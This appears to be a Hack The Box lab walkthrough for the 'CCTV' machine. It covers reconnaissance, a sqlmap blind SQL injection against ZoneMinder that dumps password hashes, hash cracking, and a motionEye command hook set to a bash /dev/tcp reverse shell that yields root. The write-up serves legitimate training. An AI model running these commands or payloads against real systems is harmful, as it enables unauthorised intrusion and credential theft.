# CCTV

<img width="100" height="443" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Walkthroughs/Boxes/CCTV/images/cctvlogo.png" />

## Linux - Easy

## User Flag

### TCP Port Scan:

First, we run an Nmap scan on our target IP to identify which TCP ports are open.

`nmap -sC -sV -p- 10.129.XXX.XXX -oN nmap_full.txt`

The results from the scan:

IMAGE

*[INSERT IMAGE HERE]*

```
┌──(kali㉿kali)-[~/Walkthroughs/Boxes/CCTV]
└─$ nmap -sC -sV 10.129.1.27                         
Starting Nmap 7.98 ( https://nmap.org ) at 2026-03-07 19:35 +0000
Nmap scan report for cctv.htb (10.129.1.27)
Host is up (0.12s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|_  256 76:1d:73:98:fa:05:f7:0b:04:c2:3b:c4:7d:e6:db:4a (ECDSA)
80/tcp open  http    Apache httpd 2.4.58
|_http-title: SecureVision CCTV & Security Solutions
Service Info: Host: default; OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 43.26 seconds
```

### UDP Port Scan:

We run this Nmap scan on our target IP to identify which UDP ports are open.

`sudo nmap -sU --top-ports 100 -sV 10.129.XXX.XXX`

The results from the scan:

```
┌──(kali㉿kali)-[~/Walkthroughs/Boxes/CCTV]
└─$ sudo nmap -sU --top-ports 100 -sV 10.129.1.27
Starting Nmap 7.98 ( https://nmap.org ) at 2026-03-07 19:41 +0000
Nmap scan report for cctv.htb (10.129.1.27)
Host is up (0.099s latency).
Not shown: 99 closed udp ports (port-unreach)
PORT   STATE         SERVICE VERSION
68/udp open|filtered dhcpc

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 208.33 seconds

```

### Open ports:

- **22**/tcp - SSH
- **80**/tcp - HTTP
- **68**/udp - DHCPC

We then add the target IP to /etc/hosts so that we may access it by hostname:

`echo "10.129.xxx.xxx cctv.htb" | sudo tee -a /etc/hosts`

Browsing to the website we find:

<img width="500" height="443" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Walkthroughs/Boxes/CCTV/images/1.png" />

We run ffuf to search for subdomains on the website:

`ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u http://facts.htb/FUZZ -ac`

```
┌──(kali㉿kali)-[~/Walkthroughs/Boxes/CCTV]
└─$ ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt \
     -u http://cctv.htb/FUZZ \
     -ac                          

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://cctv.htb/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/common.txt
 :: Follow redirects : false
 :: Calibration      : true
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

index.html              [Status: 200, Size: 6177, Words: 1643, Lines: 225, Duration: 92ms]
javascript              [Status: 301, Size: 309, Words: 20, Lines: 10, Duration: 98ms]
```

Not related to our search, we find a login page:

`http://cctv.htb/zm/`

<img width="500" height="439" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Walkthroughs/Boxes/CCTV/images/2.png" />

Upon inspecting element we find:

`http://cctv.htb/zm/index.php`

Which references:

`http://cctv.htb/zm/api`

Which returns:

<img width="500" height="337" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Walkthroughs/Boxes/CCTV/images/3.png" />

This reveals:

`CAKEPHP 2.10.24`

By absolute sheer luck we use the ZoneMinder default login of:

`admin:admin`

The page displayed to us is:

<img width="500" height="325" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Walkthroughs/Boxes/CCTV/images/4.png" />

We take note of the version number `v1.37.63`

After some research we learn about a time‑based blind SQL injection vulnerability in the tid parameter of the /zm/index.php?view=request&request=event&action=remotag endpoint.

We use sqlmap to dump the Users table, to obtain usernames and password hashes.

```
sqlmap -u "http://cctv.htb/zm/index.php?view=request&request=event&action=removetag&tid=1" --cookie="ZMSESSID=ls98m8mv1uko1mpgqrj4ivgrdc; zmSkin=classic; zmCSS=base" -p tid -D zm -T Users --dump --threads=10 --batch
```

From this we get the credentials:

User: `mark`
Pass (Bcrypt Hash): `$2y$10$prZGnazejKcuTv5bKNexXOgLyQaok0hq07LW7AJ/QNqZolbXKfFG.`

We save the hash to a file and run it with johntheripper:

john --format=bcrypt hash.txt --wordlist=/usr/share/wordlists/rockyou.txt

That gives us:

```
┌──(kali㉿kali)-[~/Walkthroughs/Boxes/CCTV]
└─$ john --format=bcrypt hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (bcrypt [Blowfish 32/64 X3])
Cost 1 (iteration count) is 1024 for all loaded hashes
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
opensesame       (?)     
1g 0:00:00:39 DONE (2026-03-07 23:46) 0.02505g/s 149.6p/s 149.6c/s 149.6C/s cristhian..tuyyo
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 
```

We now have user credentials:

User: `mark`
Password: `opensesame`

We try an SSH connection:

`ssh mark@cctv.htb`

We enter our password and obtain user access:

<img width="500" height="509" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Walkthroughs/Boxes/CCTV/images/5.png" />

This shell did not contain the user.txt flag.

Since our ZoneMinder session could not run on the internet, we create a local test-video.mp4 to generate events so that we can exploit our prior exploit of using the filter's page to execute commands as www-data:


`ffmpeg -f lavfi -i testsrc=duration=30:size=640x480:rate=30 -pix_fmt yuv420p /var/tmp/zm/test-video.mp4`

From this, we added the test-video.mp4 to our list of cameras that started generating events:

<img width="500" height="311" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Walkthroughs/Boxes/CCTV/images/6.png" />

We can now navigate to the filter section to use our prior exploit within the web app:

<img width="500" height="310" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Walkthroughs/Boxes/CCTV/images/7.png" />

Now executing this returns commands on our python listener we set up earlier.

With this we are able to get a shell as www-data:

<img width="500" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Walkthroughs/Boxes/CCTV/images/8.png" />

From here:

Internal Service Discovery

Found motionEye listening on `127.0.0.1:8765` and motion control on `127.0.0.1:7999`

Located motionEye config file at `/etc/motioneye/motion.conf` containing password for admin: `989c5a8ee87a0e9521ec81a79187d162109282f0`

Access to motionEye:

Used SSH port forwarding to access motionEye web interface from Kali:

`ssh -L 8765:127.0.0.1:8765 mark@cctv.htb`

Logged in to http://localhost:8765 with admin credentials

Reverse Shell as Root:

In motionEye settings, located "Run a command on event start" under camera options

Inserted reverse shell one-liner:


`/bin/bash -c 'bash -i >& /dev/tcp/10.10.14.96/4444 0>&1'`

Started netcat listener on Kali: `nc -lvnp 4444`

Triggered event via motion control:

<img width="500" height="315" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Walkthroughs/Boxes/CCTV/images/9.png" />


`curl "http://127.0.0.1:7999/0/action/eventstart"`

Received root shell on listener:

<img width="500" height="482" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Walkthroughs/Boxes/CCTV/images/10.png" />

Captured Flags

Located user flag in `/home/sa_mark/user.txt`

Located root flag in `/root/root.txt`
